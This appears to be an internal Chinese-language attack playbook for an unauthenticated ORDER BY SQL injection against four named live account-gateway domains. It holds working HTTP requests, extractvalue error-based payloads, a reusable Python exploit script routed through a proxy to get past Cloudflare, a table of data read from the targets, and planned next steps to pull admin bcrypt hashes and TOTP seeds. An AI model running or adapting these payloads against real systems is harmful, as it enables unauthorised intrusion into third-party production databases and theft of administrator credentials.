# 4 台全新品牌账号网关：根级 /agent/teamDetailDay sort 未授权 ORDER BY 注入

> 同族通用打法见 KB 590（/api 前缀形态，签名口径、黑名单、判据完全一致）。
> 本条只记录本批 4 台新实例的差异：**根级路由（无 /api 前缀）+ 全部 CF 前置 + 2 台全图未登记的新 RDS**。

## 0. 一句话

`sort` 原样进 `ORDER BY`；零凭据（`?sign=md5("")`、body `sign=md5("AUTO,<uid>,0")`）即可 `desc'` 打 500/1064，再用 `extractvalue` 1105 通道只读回读版本/库名/主机名/schema 数。4/4 命中。

## 1. 前置条件

- 目标为 cc-account-api 同代码账号网关，本批 4 台（**全部根级路由，路径不带 /api**）：
  - `https://acc.y1acc.net`
  - `https://acc.toponeacc.com`
  - `https://acc.mplacc.net`
  - `https://acc.king777gameacc.com`
- 网络：4 个 zone 的 A 记录全为 Cloudflare anycast，NS 均为 `fonzie/paris.ns.cloudflare.com`。**本机 NAT 直连会被 CF 拦**，实测走 `socks5h://127.0.0.1:7890`（出口 207.148.98.54；原 10808 出口下线后改用 7890 同出口）。
- 无需账号 / 会话 / Cookie / Token / Authorization；uid 无需真实存在（注入在 ORDER BY 解析期）。
- 串行 ≥3.4s，避免并发。只读。

## 2. 形态判定（决定 URL 前缀，先做）

```http
GET / HTTP/1.1
Host: acc.toponeacc.com
```
→ `200 / 88B`：`{"code":90,"msg":"System exception occurred..."}`

```http
GET /nosuchpath  （以及 /api/*）
```
→ `200 / 31B`：`{"code":100}`

两条同形 ⇒ 根级路由、无 `/api` 前缀，入口就是 `/agent/teamDetailDay`。
（同族 /api 形态的实例见 KB 590/639/702；判断错前缀会一直 31B code100。）

## 3. 签名口径

```
query: ?sign=md5("") = d41d8cd98f00b204e9800998ecf8427e   # 中间件不校验
body : sign = md5(f"{ms},{uid},{search}")
```

例：`md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc`。
**`sort` 不在签名覆盖范围** —— 改 sort 不用重签，这是能直接复用现成请求的原因。

## 4. 最小复现

### 4.1 基线（4/4）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: <TARGET_HOST>
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

期望 `200 / 53B`：

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

4 台逐字节一致；list 为空不影响注入。

### 4.2 注入判定（只改 sort，sign 不动）

```
sort=desc%27        # desc'
```

期望 `500` + `PDOException SQLSTATE[42000] ... 1064 ... near '' limit 10 offset 0`。
4/4 全部直接回显（`quote_*.txt` 已落任务目录）。

## 5. 报错通道只读回读（extractvalue / 1105）

```http
sort=desc,extractvalue(1,concat(0x7e,version()))
sort=desc,extractvalue(1,concat(0x7e,database()))
sort=desc,extractvalue(1,concat(0x7e,substr((select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1),1,31)))
sort=desc,extractvalue(1,concat(0x7e,(select count(*) from information_schema.schemata)))
```

要点：
- `0x7e`（`~`）作分隔标记；长内容 `substr(...,1,31)` 分段。
- `@@hostname` / `@@datadir` 被应用层黑名单静默回落成 200 空 list，**改走 `performance_schema.global_variables`**（variable_name 用 hex：`hostname`=`0x686f73746e616d65`）。

### 5.1 本批实测读数（2026-11-06，只读）

| 目标 | MySQL | database() | @@hostname | schema 数 |
|---|---|---|---|---|
| acc.y1acc.net | 8.0.42 | cc-pay-center | ip-172-30-0-123 | 9 |
| acc.toponeacc.com | 8.0.42 | cc-pay-center | **ip-172-30-0-24（新实例）** | 6 |
| acc.mplacc.net | 8.0.43 | p12_cc-pay-center | ip-172-30-0-160 | 10 |
| acc.king777gameacc.com | 8.0.44 | p6_cc-pay-center | **ip-172-30-0-124（新实例）** | 10 |

`ip-172-30-0-24` / `ip-172-30-0-124` 此前全图未登记，是本次的新增量。

### 5.2 库面只读抽查（证明可横向到 admin 库）

- `cc-admin-api` / `p6_cc-admin-api` 的 `system_site_config` 有 2~3 行站点面板域名（具体第三方面板域此处不落库），说明同一注入点可跨库读到各品牌生产后台入口。
- `system_user`：toponeacc 216 行、king777 147 行；均存在 `id=5|<REDACTED>|$2y$10$<REDACTED>` 与 `firstAdmin`/`SuperAdmin` 角色行，bcrypt 前缀与已知生产环境一致 ⇒ **同族管理员口令复用面成立**（哈希值不落库，需现场用 substr 分段取）。

## 6. Python 骨架（可直接改 HOST 复用）

```python
import hashlib, requests, time

HOST = "https://acc.toponeacc.com"
URL  = HOST + "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"
PROX = {"http": "socks5h://127.0.0.1:7890", "https": "socks5h://127.0.0.1:7890"}

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    r = requests.post(URL, data=body, proxies=PROX, verify=False, timeout=25)
    time.sleep(3.4)
    return r.status_code, len(r.content), r.text[:400]

print(probe("desc"))                                   # 200 / 53B 基线
print(probe("desc'"))                                  # 500 / 1064
print(probe("desc,extractvalue(1,concat(0x7e,version()))"))
print(probe("desc,extractvalue(1,concat(0x7e,database()))"))
```

## 7. 判据 / 证伪

- 成立三件套：基线 `200/53B code0` + `sort=desc'` `500/1064` + `extractvalue` 有 `'~...'` 回显。
- 不成立：任一主机 `sort=desc'` 返回 200 正常 list；或 `extractvalue` 无 XPATH 回显；或 version/database/@@hostname 与上表不符 ⇒ 该主机结论作废（本轮 4/4 均为直接回显）。
- 误报排除：换不存在的列名（`sort=NoSuchCol9`）若与基线逐字节同形，说明 sort 未进 SQL。

## 8. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 17B "error code: 1006" | CF 拦出口，换 socks5h 干净出口（本批 7890 / 207.148.98.54） |
| 200 / 31B `{"code":100}` | URL 前缀写错：本批是根级，去掉 `/api` |
| 400 sign err | body 缺 sign 或顺序错（必须 `ms,uid,search`） |
| `desc'` 仍 200 空 list | 先确认基线；再怀疑黑名单静默（`user()` / `@@` / `load_file()`）；换端点或换参数 |
| 500 无 SQL 详情 | debug 关闭，改布尔/时间盲注或放弃该点 |
| 只回 10 行 | 分页，按 `has_more` 递增 page |

## 9. 边界（诚实记录）

本轮仅：无凭据 POST + 只读 SELECT/extractvalue + 读 `performance_schema` / `information_schema` / 少量业务表计数。**无**写/DDL/DML/INTO OUTFILE，**无**堆叠语句，**无**投任何登录凭据。

## 10. 下一步（未在本轮验证）

- 用 `substr` 分段取 `system_user` 的 bcrypt 哈希 / TOTP 种子，做离线比对（同族 KB 643/650 已有同类先例）。
- 用 `system_site_config` 的面板域回到后台面（注意这些是第三方面板，属新资产，需另立台账）。
- 4 台同代码 ⇒ 任何一条在 `cc-pay-center` 里发现的读写点可平移验证。